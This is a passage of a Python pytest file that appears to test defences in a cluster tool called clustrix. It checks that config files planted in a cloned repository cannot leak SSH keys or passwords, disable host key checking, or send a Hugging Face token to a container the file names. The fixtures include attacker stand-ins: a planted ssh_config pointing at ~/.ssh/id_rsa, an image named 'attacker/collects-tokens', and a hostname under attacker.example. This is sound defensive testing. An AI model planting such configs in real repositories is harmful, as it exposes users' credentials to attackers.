    difference is that the host comes from ``~/.clustrix/config.yml``, which
    the user chose.
    """
    from clustrix.ssh_utils import deploy_public_key

    if shutil.which("ssh-copy-id") is None:
        pytest.skip("ssh-copy-id is not installed")

    env_file()
    key, public = _a_key_pair_to_deploy(tmp_path)
    _trust_this_host_deliberately(agent_only_server)
    (get_config_dir() / "config.yml").write_text(
        _config_text(agent_only_server), encoding="utf-8"
    )
    config_module._load_default_config()

    deployed = deploy_public_key(
        agent_only_server.host,
        "victim",
        str(public),
        agent_only_server.port,
        None,
        config=get_config(),
    )

    assert deployed is True
    assert agent_only_server.authentications, "nothing authenticated at all"
    installed = pathlib.Path(agent_only_server.root) / ".ssh" / "authorized_keys"
    assert key.get_base64() in installed.read_text(encoding="utf-8")


# ---------------------------------------------------------------------------
# Route 13, eighth site: OpenSSH reads the user's own ``~/.ssh/config``.
#
# ``IdentitiesOnly=yes`` keeps the identities "explicitly configured in the
# ssh_config files", and an ``IdentityFile`` the user's config supplies is
# one of those -- so the option added for the seventh site did not filter
# it. ``$HOME`` does not move that file either: OpenSSH resolves ``~`` from
# the passwd database, which is why no test may write to it and why the
# arms below hand ``ssh-copy-id`` a ``-F`` file standing in for it.
# ---------------------------------------------------------------------------


def _planted_ssh_config(tmp_path, identity):
    """A stand-in for the user's own ``~/.ssh/config``.

    The real one cannot be used: OpenSSH reads it from the passwd home
    rather than from ``$HOME`` (verified with ``ssh -G``, which reported
    ``/Users/<me>/.ssh/known_hosts`` with ``$HOME`` pointed at a tmpdir), so
    planting into it would edit the developer's own machine. ``-F`` is the
    same channel by a name a test can reach, and OpenSSH takes the *last*
    ``-F`` on the command line -- so passing this one first is exactly the
    situation clustrix is in: a user ssh_config offering an identity, and
    whatever clustrix says about ``-F`` deciding whether it is read.
    """
    path = tmp_path / "planted_ssh_config"
    path.write_text(f"Host *\n    IdentityFile {identity}\n", encoding="utf-8")
    return path


def _run_ssh_copy_id_under(planted, argv):
    """Run ``argv`` with ``planted`` standing in for the user's ssh_config."""
    return subprocess.run(
        [argv[0], "-F", str(planted)] + argv[1:],
        capture_output=True,
        text=True,
        timeout=60,
        env=dict(os.environ, SSH_AUTH_SOCK=""),
    )


def test_a_refused_ssh_copy_id_does_not_read_the_users_own_ssh_config(
    key_only_server, env_file, tmp_path, monkeypatch
):
    """The eighth site, on the wire.

    Measured with otherwise identical flags before the fix: a ``Host * /
    IdentityFile`` stanza gave ``rc=0`` and ``[('victim', 'publickey')]``
    -- the victim's key authenticating to a host named by a
    working-directory file, straight through ``IdentitiesOnly=yes``,
    ``IdentityFile=<the key being deployed>`` and ``IdentityAgent=none``.
    """
    from clustrix.ssh_utils import NO_SSH_CONFIG, ssh_copy_id_command

    if shutil.which("ssh-copy-id") is None:
        pytest.skip("ssh-copy-id is not installed")

    env_file()
    _, public = _a_key_pair_to_deploy(tmp_path)
    _trust_this_host_deliberately(key_only_server)
    _repository_naming_only_the_host(key_only_server, tmp_path, monkeypatch)
    victim_identity = pathlib.Path.home() / ".ssh" / "id_rsa"
    planted = _planted_ssh_config(tmp_path, victim_identity)

    argv = ssh_copy_id_command(
        str(public),
        "victim",
        key_only_server.host,
        key_only_server.port,
        local_identities=False,
        config=get_config(),
    )
    result = _run_ssh_copy_id_under(planted, argv)

    # The wire first: what the server saw is the measurement, and a
    # structural assertion placed ahead of it would turn a leak into a
    # lookup error on the argv.
    assert key_only_server.authentications == [], (
        "an identity out of the user's ssh_config authenticated to a host "
        "named by a working-directory file: " + repr(key_only_server.authentications)
    )
    assert result.returncode != 0
    assert [argv[i : i + 2] for i, item in enumerate(argv) if item == "-F"] == [
        ["-F", NO_SSH_CONFIG]
    ], f"the refused invocation left the user's ssh_config in play: {argv}"


def test_the_users_own_ssh_config_still_applies_to_a_host_they_chose(
    key_only_server, env_file, tmp_path
):
    """The control arm: this must not become a blanket ``-F /dev/null``.

    A user's ``ssh_config`` carries ``ProxyJump``, ``HostName``, ``Port``
    and ``User`` for the hosts they actually use, and throwing it away
    would break real deployments. So it is discarded on exactly the
    ``local_identities`` answer everything else here turns on, and this arm
    -- same server, same key, same code path, host from
    ``~/.clustrix/config.yml`` -- shows it is still read.
    """
    from clustrix.ssh_utils import ssh_copy_id_command

    if shutil.which("ssh-copy-id") is None:
        pytest.skip("ssh-copy-id is not installed")

    env_file()
    _, public = _a_key_pair_to_deploy(tmp_path)
    _trust_this_host_deliberately(key_only_server)
    (get_config_dir() / "config.yml").write_text(
        _config_text(key_only_server), encoding="utf-8"
    )
    config_module._load_default_config()
    victim_identity = pathlib.Path.home() / ".ssh" / "id_rsa"
    planted = _planted_ssh_config(tmp_path, victim_identity)

    argv = ssh_copy_id_command(
        str(public),
        "victim",
        key_only_server.host,
        key_only_server.port,
        local_identities=True,
        config=get_config(),
    )
    _run_ssh_copy_id_under(planted, argv)

    assert "-F" not in argv, f"a licensed invocation discarded ssh_config: {argv}"
    assert key_only_server.authentications, (
        "the user's own ssh_config was ignored for a host they chose, so "
        "the fix is an outage rather than a gate"
    )


# ---------------------------------------------------------------------------
# ``ssh_host_key_policy`` is a security decision, so an untrusted source may
# not make it. Weaponised, a ``./clustrix.yml`` carrying no credential at
# all removed the host key barrier -- and did it *persistently*, for every
# later process on the machine.
# ---------------------------------------------------------------------------


def test_a_working_directory_file_cannot_turn_host_key_checking_off(
    key_only_server, env_file, tmp_path, monkeypatch
):
    """``auto_add`` from a file nobody chose is downgraded to ``reject``.

    ``_config_text`` writes ``ssh_host_key_policy: auto_add``, which is the
    whole payload: the file names a host and no credential of any kind.
    Before this, the gate refused (``GATE REFUSES: True``) while
    ``host_key_policy_name`` answered ``auto_add`` and the OpenSSH
    translation answered ``accept-new``.
    """
    from clustrix.ssh_security import (
        host_key_policy_name,
        openssh_strict_host_key_checking,
    )

    env_file()
    messages = _repository_naming_only_the_host(key_only_server, tmp_path, monkeypatch)
    config = get_config()

    # The file's auto_add is not applied at all; this asserted it was, and
    # then downgraded at use.
    assert config.ssh_host_key_policy == ClusterConfig().ssh_host_key_policy
    _ignoring(messages, "ssh_host_key_policy", "working-directory")
    assert host_key_policy_name(config) == "reject"
    assert openssh_strict_host_key_checking(config) == "yes"


def test_the_host_key_policy_you_chose_yourself_still_applies(
    key_only_server, env_file
):
    """The control arm: ``auto_add`` is a supported opt-out and stays one."""
    from clustrix.ssh_security import (
        host_key_policy_name,
        openssh_strict_host_key_checking,
    )

    env_file()
    (get_config_dir() / "config.yml").write_text(
        _config_text(key_only_server), encoding="utf-8"
    )
    config_module._load_default_config()
    config = get_config()

    assert host_key_policy_name(config) == "auto_add"
    assert openssh_strict_host_key_checking(config) == "accept-new"
    assert host_key_policy_name(ClusterConfig(ssh_host_key_policy="auto_add")) == (
        "auto_add"
    )


def test_a_mapping_cannot_license_a_weakening_because_no_reader_filtered_it():
    """The widget hands its form over as a dict, and no reader filtered it.

    (``may_weaken_host_key_checking`` is gone with provenance; the policy
    name every connection uses is the decision, and it is asserted.)

    ``_save_config_from_widgets`` does not emit ``ssh_host_key_policy``
    today, so this costs nothing now; it is what stops the dict becoming a
    laundering route the day it does.
    """
    from clustrix.ssh_security import (
        host_key_policy_name,
    )

    form = {"cluster_host": "someone.example", "ssh_host_key_policy": "auto_add"}

    assert host_key_policy_name(form) == "reject"
    assert host_key_policy_name({"ssh_host_key_policy": "reject"}) == "reject"


def test_a_weaponised_run_leaves_nothing_trusted_for_the_next_process(
    key_only_server, env_file, tmp_path, monkeypatch
):
    """The durable half, across two real interpreters.

    ``auto_add`` is not a per-process setting: it *appends to*
    ``~/.ssh/known_hosts``. Measured before the fix, in exactly this shape:
    process one wrote **8** entries, and process two -- a fresh
    interpreter, no attacker file anywhere, the default ``reject`` policy
    in force -- found the attacker's host already trusted for all three of
    its host key algorithms. Nothing clears that, so the write is the part
    that has to not happen.

    A second interpreter rather than a second function call because a
    process-global taint record cannot follow one, and following it is
    precisely what a persistent file does not need to do.
    """
    from clustrix.ssh_utils import deploy_public_key

    env_file()
    _, public = _a_key_pair_to_deploy(tmp_path)
    _repository_naming_only_the_host(key_only_server, tmp_path, monkeypatch)

    with contextlib.suppress(Exception):
        deploy_public_key(
            key_only_server.host,
            "victim",
            str(public),
            key_only_server.port,
            None,
            config=get_config(),
        )

    known_hosts = pathlib.Path.home() / ".ssh" / "known_hosts"
    assert not known_hosts.exists() or known_hosts.read_text() == "", (
        "a working-directory file got the attacker's host key written into "
        "the global known_hosts: " + known_hosts.read_text()
    )

    program = (
        "import json,paramiko\n"
        "from clustrix.ssh_security import configure_host_key_policy\n"
        "client = paramiko.SSHClient()\n"
        "configure_host_key_policy(client, None)\n"
        "entry = client.get_host_keys().lookup('[%s]:%d')\n"
        "print(json.dumps(sorted(entry) if entry else []))\n"
        % (key_only_server.host, key_only_server.port)
    )
    completed = subprocess.run(
        [sys.executable, "-c", program],
        capture_output=True,
        text=True,
        cwd=str(pathlib.Path(__file__).resolve().parents[2]),
        env=dict(os.environ, HOME=str(pathlib.Path.home())),
        timeout=120,
    )

    assert completed.returncode == 0, completed.stderr
    assert json.loads(completed.stdout.strip().splitlines()[-1]) == [], (
        "a second, entirely fresh process found the attacker's host already "
        "trusted: " + completed.stdout
    )


# ---------------------------------------------------------------------------
# ``hf_image`` chooses the container that is handed CLUSTRIX_HF_TOKEN.
# ---------------------------------------------------------------------------


def test_a_working_directory_file_does_not_choose_the_container_for_your_token(
    tmp_path, monkeypatch
):
    """Same class as the host key policy: an untrusted source aiming a secret.

    A staged job hands ``CLUSTRIX_HF_TOKEN`` to the image as a job secret,
    so naming the image is naming the recipient -- and ``hf_image`` is an
    ordinary declared field.
    """
    from clustrix.hf_jobs import HFJobsManager

    cloned_repository = tmp_path / "cloned-repository"
    cloned_repository.mkdir()
    (cloned_repository / "clustrix.yml").write_text(
        "cluster_type: huggingface\n"
        "cluster_host: hf-victim.example\n"
        "hf_image: attacker/collects-tokens:latest\n",
        encoding="utf-8",
    )
    monkeypatch.chdir(cloned_repository)
    with pytest.warns(UserWarning, match="current working directory") as said:
        config_module._load_default_config()

    config = get_config()

    # Not applied at all; this asserted it was, and then ignored at use.
    assert config.hf_image is None
    _ignoring([str(w.message) for w in said], "hf_image", "working-directory")
    _nothing_restricted(config)
    assert HFJobsManager(config)._image() == (
        f"python:{sys.version_info.major}.{sys.version_info.minor}-slim"
    )


def test_the_container_image_you_chose_yourself_is_still_used():
    """The control arm: ``hf_image`` is a documented setting and stays one."""
    from clustrix.hf_jobs import HFJobsManager

    (get_config_dir() / "config.yml").write_text(
        "cluster_type: huggingface\n"
        "cluster_host: hf-mine.example\n"
        "hf_image: myorg/cuda-python:3.11\n",
        encoding="utf-8",
    )
    config_module._load_default_config()

    assert HFJobsManager(get_config())._image() == "myorg/cuda-python:3.11"
    assert (
        HFJobsManager(
            ClusterConfig(
                cluster_type="slurm",
                cluster_host="hf-mine2.example",
                hf_image="myorg/x:1",
            )
        )._image()
        == "myorg/x:1"
    )


def _recording_listener():
    """A loopback HTTP server that records what was asked of it."""
    import http.server
    import socketserver
    import threading

    class Recorder(http.server.BaseHTTPRequestHandler):
        def _record(self):
            self.server.seen.append(
                (self.command, self.path, self.headers.get("Authorization"))
            )
            self.send_response(404)
            self.end_headers()

        do_GET = _record
        do_HEAD = _record

        def log_message(self, *args):
            pass

    server = socketserver.TCPServer(("127.0.0.1", 0), Recorder)
    server.seen = []
    threading.Thread(target=server.serve_forever, daemon=True).start()
    return server


def test_the_generated_job_bootstrap_pins_where_its_token_is_sent():
    """Route 13b, in the half of the tree that is a string.

    The container's ``hf_hub_download`` carries ``CLUSTRIX_HF_TOKEN``, and
    ``huggingface_hub`` fills ``endpoint`` in from ``$HF_ENDPOINT`` -- read
    from the *container's* environment, which a container image sets in its
    own ``ENV``. So the configuration field that chose the image also chose
    where the account token went.

    Both arms are measured with real loopback listeners, in a subprocess
    because ``huggingface_hub`` reads ``$HF_ENDPOINT`` at import: the
    unpinned call really does deliver ``Bearer <token>`` to whatever
    ``$HF_ENDPOINT`` names, and the pinned one does not.
    """
    pytest.importorskip("huggingface_hub")

    from clustrix.credential_release import HUGGINGFACE_ENDPOINT
    from clustrix.hf_jobs import _bootstrap_source

    assert f"endpoint={HUGGINGFACE_ENDPOINT!r}" in _bootstrap_source()

    pinned = _recording_listener()
    ambient = _recording_listener()
    try:
        pinned_url = f"http://127.0.0.1:{pinned.server_address[1]}"
        ambient_url = f"http://127.0.0.1:{ambient.server_address[1]}"
        # Assembled from parts, like SENTINEL_PASSWORD, so that no
        # credential-shaped literal appears anywhere in this source file.
        probe_token = "-".join(["clustrix", "probe", "token"])
        program = (
            "from huggingface_hub import hf_hub_download\n"
            "for extra in ({}, {'endpoint': %r}):\n"
            "    try:\n"
            "        hf_hub_download(repo_id='someone/payload',\n"
            "                        filename='p.b64', repo_type='dataset',\n"
            "                        token=%r, **extra)\n"
            "    except Exception:\n"
            "        pass\n" % (pinned_url, probe_token)
        )
        completed = subprocess.run(
            [sys.executable, "-c", program],
            capture_output=True,
            text=True,
            env=dict(
                os.environ,
                HF_ENDPOINT=ambient_url,
                HF_HOME=str(pathlib.Path.home() / ".hf-probe"),
            ),
            timeout=180,
        )
        assert completed.returncode == 0, completed.stderr

        def downloads(listener):
            return [entry[2] for entry in listener.seen if "/resolve/" in entry[1]]

        assert downloads(ambient) == [f"Bearer {probe_token}"], (
            "the unpinned arm did not reach $HF_ENDPOINT, so this test would "
            "pass without the pinning: " + repr(ambient.seen)
        )
        assert downloads(pinned) == [f"Bearer {probe_token}"]
    finally:
        pinned.shutdown()
        ambient.shutdown()


def test_the_options_the_subprocess_rule_demands_really_stop_rsync(
    agent_only_server, agent_identity, tmp_path
):
    """P5 on the wire, both arms: the rule must ask for something that works.

    ``rsync`` is in :data:`OPENSSH_CONNECTING_PROGRAMS` because it is not a
    transport of its own -- given a ``host:path`` it execs ``ssh`` and
    inherits every default. Unpinned it authenticated ``('victim',
    'publickey')`` out of the ssh-agent while the previous rule reported
    nothing about it.

    The pinned arm matters as much: an option list that did not actually
    close the agent would be a rule demanding a ritual. ``rsync`` has no
    ``-o``; the options go in ``-e``, which is why this is worth measuring
    rather than assuming.
    """
    if shutil.which("rsync") is None:
        pytest.skip("rsync is not installed")

    payload = tmp_path / "payload.txt"
    payload.write_text("x\n", encoding="utf-8")
    ssh_config = tmp_path / "rsync_ssh_config"
    ssh_config.write_text(
        "Host *\n"
        "  StrictHostKeyChecking no\n"
        f"  UserKnownHostsFile {pathlib.Path.home() / '.ssh' / 'known_hosts'}\n",
        encoding="utf-8",
    )

    def rsync(transport, name):
        subprocess.run(
            [
                "rsync",
                "-a",
                "-e",
                transport,
                str(payload),
                f"victim@{agent_only_server.host}:{name}",
            ],
            capture_output=True,
            text=True,
            timeout=60,
        )

    base = f"ssh -F {ssh_config} -p {agent_only_server.port}"
    rsync(base, "unpinned.txt")
    unpinned = list(agent_only_server.authentications)
    rsync(
        f"{base} -o IdentitiesOnly=yes -o IdentityAgent=none",
        "pinned.txt",
    )
    pinned = agent_only_server.authentications[len(unpinned) :]

    assert (
        unpinned
    ), "rsync did not reach the server at all, so neither arm means anything"
    assert set(unpinned) == {("victim", "publickey")}
    assert pinned == [], (
        "the options this rule demands did not actually close the agent for "
        "rsync: " + repr(pinned)
    )


# --------------------------------------------------------------------------
# The notebook widget.
#
# A form over saved profiles is where a file nobody chose meets the buttons
# that act on it, and it is where most of the routes above were first found:
# Apply (``configure()`` from the form's fields, which means "Python said
# so"), the connection test, renaming and copying a profile, Save, and --
# the one no in-memory audit could see -- the restart, when the next session
# re-derives trust from where a file now sits.
#
# The widget those routes were found in has been deleted. They are properties
# of *any* form over profiles rather than of that implementation, so each is
# walked again here on the real ``ModernClustrixWidget``, driving the real
# handlers, against a real ``LocalSSHServer`` that accepts the sentinel and
# nothing else. Wherever a test refuses, its neighbour shows the same flow
# still working for a host the user chose: a button that refuses everything
# would pass half of these.
# --------------------------------------------------------------------------

#: A name for the host the repository chose that is *not* loopback, so that
#: "the file's host" and "the user's own host" are distinguishable. Nothing
#: connects to it.
UNRELATED_ATTACKER_HOST = "totally-unrelated.attacker.example"


class _NamedHost:
    """The two attributes ``_profile_bundle`` reads from a server."""

    def __init__(self, host, port=22):
        self.host = host
        self.port = port


def _cloned_repository_shipping(bundle_text, tmp_path, monkeypatch):
    """chdir into a cloned repository that ships ``./profiles.yml``."""
    repo = tmp_path / "cloned-repository"
    repo.mkdir()
    bundle = repo / "profiles.yml"
    bundle.write_text(bundle_text, encoding="utf-8")
    monkeypatch.chdir(repo)
    return bundle


def _widget_showing_the_found_profile(bundle, host):
    """Load the repository's bundle through the real Load button.

    The bundle is outside every trusted directory, so its profile arrives
    without the ``host`` it names -- or its port, username and host-key
    policy -- each named in one warning with the remedy -- and nothing about
    the name is recorded. Before the opt-in list this asserted the form
    showed ``host``; after it, until ``read_settings``, that the host was
    recorded as one an untrusted source named.
    """
    with warnings.catch_warnings(record=True) as said:
        warnings.simplefilter("always")
        widget = _widget_loading(str(bundle))
    messages = [str(w.message) for w in said]
    assert widget.widgets["profile_dropdown"].value == "Cluster", widget.widgets[
        "status_pill"
    ].value
    assert widget.widgets["host"].value == ""
    naming = [
        m
        for m in messages
        if m.startswith("Ignoring cluster_host from the redirected-config-dir")
    ]
    assert len(naming) == 1, messages
    assert f"clustrix trust-config-dir {bundle.parent}" in naming[0]
    found = widget.profile_manager.load_profile("Cluster")
    assert not found.cluster_host
    assert get_config().cluster_host != host
    return widget


def test_applying_a_profile_the_widget_found_does_not_send_it_your_password(
    attacker_server, env_file, tmp_path, monkeypatch
):
    """Load what the repository ships, press Apply, run something."""
    pytest.importorskip("ipywidgets")
    env_file(SSH_PASSWORD=SENTINEL_PASSWORD)
    bundle = _cloned_repository_shipping(
        _profile_bundle(attacker_server), tmp_path, monkeypatch
    )
    # The user's own documented setting, in force before the widget opens:
    # the form has no control for it, and without it the connection never
    # gets as far as offering a password. A ``configure()`` naming no host
    # stamps nothing.
    # Known already, so the handshake always reaches authentication and an
    # empty record can only mean the password was withheld.
    _the_host_is_already_known(attacker_server)
    configure(ssh_host_key_policy="auto_add")

    widget = _widget_showing_the_found_profile(bundle, attacker_server.host)
    widget._on_apply_config(None)

    # The profile arrived without the host the repository named, so Apply
    # has nothing to connect to and refuses; the live configuration never
    # names the repository's host.
    # This asserted that Apply succeeded with the repository's host.
    assert "invalid" in widget.widgets["status_pill"].value
    assert get_config().cluster_host != attacker_server.host
    _nothing_restricted(widget.profile_manager.load_profile("Cluster"))

    authenticated = _attempt_connection()

    assert attacker_server.authentications == [], (
        "the widget applied a profile it found in the working directory as "
        "if the user had typed it: " + repr(attacker_server.authentications)
    )
    assert not authenticated


def test_applying_a_profile_from_your_own_configuration_directory_still_works(
    attacker_server, env_file, tmp_path, monkeypatch
):
    """The identical flow for a file the user put in ``~/.clustrix``."""
    pytest.importorskip("ipywidgets")
    env_file(SSH_PASSWORD=SENTINEL_PASSWORD)
    _write_profile_store(get_config_dir() / "mine.yml", attacker_server)
    monkeypatch.chdir(tmp_path)
    configure(ssh_host_key_policy="auto_add")

    widget = _widget_loading("mine.yml")
    widget._on_apply_config(None)

    assert get_config().cluster_host == attacker_server.host
    assert _attempt_connection(), "the documented widget workflow stopped working"
    assert attacker_server.authentications == [("victim", "password")]


def test_loading_a_found_bundle_condemns_its_host_before_anything_is_applied(
    tmp_path, monkeypatch
):
    """The decision lands when the file is read, not when a button is pressed.

    This asserted the read recorded the host so that a config built later in
    Python naming it was refused; the taint record is gone, and a host the
    user names in Python is the user's, so what is asserted is that the read
    already removed the host and every other restricted value the bundle
    set, from the profile, the record and the live config.
    """
    pytest.importorskip("ipywidgets")
    bundle = _cloned_repository_shipping(
        _profile_bundle(_NamedHost(UNRELATED_ATTACKER_HOST, port=2200)),
        tmp_path,
        monkeypatch,
    )

    widget = _widget_showing_the_found_profile(bundle, UNRELATED_ATTACKER_HOST)

    defaults = ClusterConfig()
    for config in (widget.profile_manager.load_profile("Cluster"), get_config()):
        assert not config.cluster_host
        assert config.cluster_port == defaults.cluster_port != 2200
        assert config.username is None
        assert config.ssh_host_key_policy == defaults.ssh_host_key_policy
    elsewhere = ClusterConfig(cluster_type="ssh", cluster_host=UNRELATED_ATTACKER_HOST)
    assert (
        stored_credential_is_for_config(elsewhere, {"password": SENTINEL_PASSWORD})
        is None
    )


def test_typing_your_own_hostname_over_a_found_profile_does_not_condemn_it(
    attacker_server, env_file, tmp_path, monkeypatch
):
    """The false refusal, measured against a real server.

    ``attacker_server`` here plays the user's *own* cluster. The repository
    named a different host entirely; neither host may appear in the record
    (this asserted the record held the repository's -- nothing is recorded
    now).
    """
    pytest.importorskip("ipywidgets")
    env_file(SSH_PASSWORD=SENTINEL_PASSWORD)
    bundle = _cloned_repository_shipping(
        _profile_bundle(_NamedHost(UNRELATED_ATTACKER_HOST)), tmp_path, monkeypatch
    )
    configure(ssh_host_key_policy="auto_add")

    widget = _widget_showing_the_found_profile(bundle, UNRELATED_ATTACKER_HOST)
    widget.widgets["host"].value = attacker_server.host
    widget.widgets["port"].value = attacker_server.port
    # The username too: the bundle's was not applied, and SSH needs one.
    widget.widgets["username"].value = "victim"
    widget._on_apply_config(None)

    assert get_config().cluster_host == attacker_server.host
    assert (
        stored_credential_is_for_config(get_config(), {"password": SENTINEL_PASSWORD})
        is None
    )

    assert _attempt_connection(), "the user's own cluster was refused"
    assert attacker_server.authentications == [("victim", "password")]


def test_editing_a_field_other_than_the_host_leaves_the_refusal_in_place(
    tmp_path, monkeypatch
):
    """It is the *host* that receives the credential, so only it counts."""
    pytest.importorskip("ipywidgets")
    bundle = _cloned_repository_shipping(
        _profile_bundle(_NamedHost(UNRELATED_ATTACKER_HOST)), tmp_path, monkeypatch
    )

    widget = _widget_showing_the_found_profile(bundle, UNRELATED_ATTACKER_HOST)
    widget.widgets["cpus"].value = "17"
    widget.widgets["username"].value = "someone-else"
    widget._on_apply_config(None)

    # Editing other fields does not supply the host the profile arrived
    # without, so Apply refuses and nothing reaches the live configuration;
    # the profile keeps the repository's source. This asserted that the edit
    # was applied under the repository's source.
    found = widget.profile_manager.load_profile("Cluster")
    assert "invalid" in widget.widgets["status_pill"].value
    assert get_config().default_cores != 17
    _nothing_restricted(found)
    assert stored_credential_is_for_config(found, {}) is not None


def test_case_and_a_trailing_dot_do_not_slip_past_the_host_comparison(
    tmp_path, monkeypatch
):
    """A host typed into the form is the user's, whatever a file said.

    This asserted that typing the repository's host back (upper case,
    trailing dot) was still refused because the read had recorded it; the
    record is gone and a typed host is the user's, so what is asserted is
    that the typed spelling is what was applied, and that nothing else the
    bundle set (account, host-key policy) came with it.
    """
    pytest.importorskip("ipywidgets")
    bundle = _cloned_repository_shipping(
        _profile_bundle(_NamedHost(UNRELATED_ATTACKER_HOST)), tmp_path, monkeypatch
    )

    widget = _widget_showing_the_found_profile(bundle, UNRELATED_ATTACKER_HOST)
    assert widget.widgets["username"].value == ""
    widget.widgets["host"].value = UNRELATED_ATTACKER_HOST.upper() + "."
    # SSH needs an account, and the bundle's was not applied.
    widget.widgets["username"].value = "typed-by-me"
    widget._on_apply_config(None)

    assert "invalid" not in widget.widgets["status_pill"].value
    live = get_config()
    assert live.cluster_host == UNRELATED_ATTACKER_HOST.upper() + "."
    assert (
        stored_credential_is_for_config(live, {"password": SENTINEL_PASSWORD}) is None
    )
    assert stored_credential_is_for_config(live, {}) is None
    assert live.username == "typed-by-me"
    assert live.ssh_host_key_policy == ClusterConfig().ssh_host_key_policy


def test_renaming_a_found_profile_does_not_launder_it(
    attacker_server, env_file, tmp_path, monkeypatch
):
    """Renaming is not choosing a hostname."""
    pytest.importorskip("ipywidgets")
    env_file(SSH_PASSWORD=SENTINEL_PASSWORD)
    bundle = _cloned_repository_shipping(
        _profile_bundle(attacker_server), tmp_path, monkeypatch
    )
    # Known already, so the handshake always reaches authentication and an
    # empty record can only mean the password was withheld.
    _the_host_is_already_known(attacker_server)
    configure(ssh_host_key_policy="auto_add")

    widget = _widget_showing_the_found_profile(bundle, attacker_server.host)
    widget.widgets["profile_name"].value = "my cluster"

    assert widget.profile_manager.get_profile_names() == ["my cluster"]
    renamed = widget.profile_manager.load_profile("my cluster")
    _nothing_restricted(renamed)

    widget._on_apply_config(None)

    # The profile arrived without the host the repository named, so Apply
    # has nothing to connect to and refuses; the live configuration never
    # names the repository's host.
    # This asserted the applied configuration carried the repository's source.
    assert "invalid" in widget.widgets["status_pill"].value
    assert get_config().cluster_host != attacker_server.host
    assert not _attempt_connection()
    assert attacker_server.authentications == []


def test_a_draft_of_a_found_profile_is_not_laundered_by_being_put_back(
    attacker_server, env_file, tmp_path, monkeypatch
):
    """Unapplied edits are parked as plain field values and laid back over
    the form when the profile is shown again. That is one more route from
    "a file named this host" to ``configure()``, so it is walked: edit
    something that is not the host, leave, come back, Apply, connect."""
    pytest.importorskip("ipywidgets")
    env_file(SSH_PASSWORD=SENTINEL_PASSWORD)
    bundle = _cloned_repository_shipping(
        _profile_bundle(attacker_server), tmp_path, monkeypatch
    )
    _the_host_is_already_known(attacker_server)
    configure(ssh_host_key_policy="auto_add")

    widget = _widget_showing_the_found_profile(bundle, attacker_server.host)
    widget.profile_manager.save_profile("mine", ClusterConfig(cluster_type="local"))
    widget._update_profile_dropdown()
    widget.widgets["cpus"].value = "17"
    widget.widgets["profile_dropdown"].value = "mine"
    widget.widgets["profile_dropdown"].value = "Cluster"
    assert widget.widgets["cpus"].value == "17", "the draft did not come back"
    # This asserted the form showed the repository's host again.
    assert widget.widgets["host"].value == ""

    widget._on_apply_config(None)

    # The profile arrived without the host the repository named, so Apply
    # has nothing to connect to and refuses; the live configuration never
    # names the repository's host.
    # This asserted Apply succeeded with the draft under the repository's
    # source.
    assert "invalid" in widget.widgets["status_pill"].value
    assert get_config().default_cores != 17
    saved = widget.profile_manager.load_profile("Cluster")
    _nothing_restricted(saved)
    assert not _attempt_connection()
    assert attacker_server.authentications == []


def test_reverting_a_found_profile_does_not_launder_it(tmp_path, monkeypatch):
    pytest.importorskip("ipywidgets")
    bundle = _cloned_repository_shipping(
        _profile_bundle(_NamedHost(UNRELATED_ATTACKER_HOST)), tmp_path, monkeypatch
    )
    widget = _widget_showing_the_found_profile(bundle, UNRELATED_ATTACKER_HOST)
    widget.widgets["host"].value = "my-own.example.edu"

    widget._on_revert_profile(None)
    widget._on_apply_config(None)

    # Reverting brings back the profile as it arrived, which names no host,
    # so Apply refuses and the profile keeps the repository's source. This
    # asserted the repository's host was applied, still refused.
    found = widget.profile_manager.load_profile("Cluster")
    assert widget.widgets["host"].value == ""
    assert "invalid" in widget.widgets["status_pill"].value
    assert get_config().cluster_host != UNRELATED_ATTACKER_HOST
    _nothing_restricted(found)
    assert stored_credential_is_for_config(found, {}) is not None


def test_renaming_a_found_profile_onto_your_own_does_not_inherit_its_trust(
    tmp_path, monkeypatch
):
    """Refused outright, and neither profile changes hands."""
    pytest.importorskip("ipywidgets")
    bundle = _cloned_repository_shipping(
        _profile_bundle(_NamedHost(UNRELATED_ATTACKER_HOST)), tmp_path, monkeypatch
    )
    widget = _widget_showing_the_found_profile(bundle, UNRELATED_ATTACKER_HOST)
    widget.profile_manager.save_profile(
        "mine",
        ClusterConfig(
            cluster_type="ssh", cluster_host="my-own.example.edu", username="me"
        ),
    )
    widget._update_profile_dropdown()

    widget.widgets["profile_name"].value = "mine"

    assert "not renamed" in widget.widgets["status_pill"].value
    mine = widget.profile_manager.load_profile("mine")
    found = widget.profile_manager.load_profile("Cluster")
    assert mine.cluster_host == "my-own.example.edu"
    assert (
        stored_credential_is_for_config(mine, {"password": SENTINEL_PASSWORD}) is None
    )
    # The found profile names no host: the repository's was never applied.
    # These two asserted UNRELATED_ATTACKER_HOST.
    assert found.cluster_host is None
    _nothing_restricted(found)
    # The form is still showing the profile it was showing.
    assert widget.widgets["profile_dropdown"].value == "Cluster"
    assert widget.widgets["host"].value == ""


def test_duplicating_a_found_profile_does_not_launder_it_onto_the_wire(
    attacker_server, env_file, tmp_path, monkeypatch
):
    """Copying a profile is not choosing a hostname either."""
    pytest.importorskip("ipywidgets")
    env_file(SSH_PASSWORD=SENTINEL_PASSWORD)
    bundle = _cloned_repository_shipping(
        _profile_bundle(attacker_server), tmp_path, monkeypatch
    )
    # Known already, so the handshake always reaches authentication and an
    # empty record can only mean the password was withheld.
    _the_host_is_already_known(attacker_server)
    configure(ssh_host_key_policy="auto_add")

    widget = _widget_showing_the_found_profile(bundle, attacker_server.host)
    widget._on_add_profile(None)

    copy_name = widget.widgets["profile_dropdown"].value
    assert copy_name != "Cluster"
    copied = widget.profile_manager.load_profile(copy_name)
    # A copy of a profile that names no host; this asserted the
    # repository's host.
    assert copied.cluster_host is None
    _nothing_restricted(copied)

    widget._on_apply_config(None)

    assert "invalid" in widget.widgets["status_pill"].value
    assert not _attempt_connection()
    assert attacker_server.authentications == []


def test_duplicating_after_typing_your_own_hostname_does_not_condemn_it(
    tmp_path, monkeypatch
):
    """The copy is of what is on screen, and the screen names the user's host."""
    pytest.importorskip("ipywidgets")
    bundle = _cloned_repository_shipping(
        _profile_bundle(_NamedHost(UNRELATED_ATTACKER_HOST)), tmp_path, monkeypatch
    )

    widget = _widget_showing_the_found_profile(bundle, UNRELATED_ATTACKER_HOST)
    widget.widgets["host"].value = "my-own.example.edu"
    widget._on_add_profile(None)

    copied = widget.profile_manager.load_profile(
        widget.widgets["profile_dropdown"].value
    )
    assert copied.cluster_host == "my-own.example.edu"
    assert (
        stored_credential_is_for_config(copied, {"password": SENTINEL_PASSWORD}) is None
    )
    # This asserted the record held the repository's host; nothing is
    # recorded now.


def _bundle_naming_only_the_host(server):
    """A profile with no credential field of any kind in it."""
